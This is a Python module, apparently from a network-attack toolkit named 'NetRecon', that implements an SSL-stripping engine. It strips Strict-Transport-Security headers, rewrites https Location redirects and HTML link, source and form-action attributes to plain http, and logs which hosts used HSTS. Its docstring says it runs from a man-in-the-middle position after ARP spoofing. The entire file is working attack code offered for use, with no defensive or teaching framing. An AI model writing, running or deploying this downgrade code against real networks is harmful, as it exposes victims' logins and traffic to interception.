"""
NetRecon — SSL Stripper
Downgrades HTTPS connections to HTTP by:
- Rewriting Location: https:// → http://
- Stripping Strict-Transport-Security headers
- Rewriting href/src/action in HTML bodies
Requires transparent HTTP proxy position (after ARP MITM).
"""

from __future__ import annotations
import re
from typing import Optional

_HSTS_DOMAINS: set[str] = set()   # populated as we see HSTS headers


def strip_ssl_headers(headers: dict) -> dict:
    """Modify response headers to remove HTTPS enforcement.

    - Removes ``Strict-Transport-Security``
    - Rewrites ``Location: https://`` → ``http://``

    Args:
        headers: Dict of response headers (modified in place).

    Returns:
        Modified headers dict.
    """
    headers.pop("Strict-Transport-Security", None)
    headers.pop("strict-transport-security", None)

    loc = headers.get("Location") or headers.get("location", "")
    if loc.startswith("https://"):
        headers["Location"] = "http://" + loc[8:]

    return headers


def strip_ssl_body(html: str) -> str:
    """Rewrite ``https://`` to ``http://`` in an HTML response body.

    Handles href, src, action, and background attributes.

    Args:
        html: Raw HTML text.

    Returns:
        HTML with all HTTPS links downgraded to HTTP.
    """
    return re.sub(r'(href|src|action|background)=["\']https://', r'\1="http://', html)


def detect_hsts(host: str, headers: dict) -> bool:
    """Check if a host sends HSTS and track it.

    Args:
        host:    Hostname.
        headers: Response headers dict.

    Returns:
        True if the host is HSTS-protected (response contains HSTS header).
    """
    if "Strict-Transport-Security" in headers or "strict-transport-security" in headers:
        _HSTS_DOMAINS.add(host)
        return True
    return False


def is_hsts_protected(host: str) -> bool:
    """Return True if we've previously seen an HSTS header from this host."""
    return host in _HSTS_DOMAINS


def get_hsts_domains() -> list[str]:
    """Return list of all HSTS-protected domains detected this session."""
    return sorted(_HSTS_DOMAINS)


class SSLStripper:
    """Stateful SSL stripping engine with logging.

    Designed to be called from the HTTPInterceptor response hook.

    Usage::

        stripper = SSLStripper()

        # In response hook:
        modified_headers = stripper.process_headers(host, resp_headers)
        modified_body    = stripper.process_body(resp_body)
    """

    def __init__(self):
        self._stripped_count = 0
        self._log: list[dict] = []

    def process_headers(self, host: str, headers: dict) -> dict:
        """Strip HSTS and rewrite Location headers. Log the event."""
        was_hsts = detect_hsts(host, headers)
        modified = strip_ssl_headers(dict(headers))
        if was_hsts or modified.get("Location") != headers.get("Location"):
            self._stripped_count += 1
            self._log.append({"host": host, "hsts": was_hsts})
        return modified

    def process_body(self, html: str) -> str:
        """Rewrite https links in HTML body."""
        return strip_ssl_body(html)

    def stats(self) -> dict:
        return {
            "stripped":      self._stripped_count,
            "hsts_domains":  get_hsts_domains(),
        }
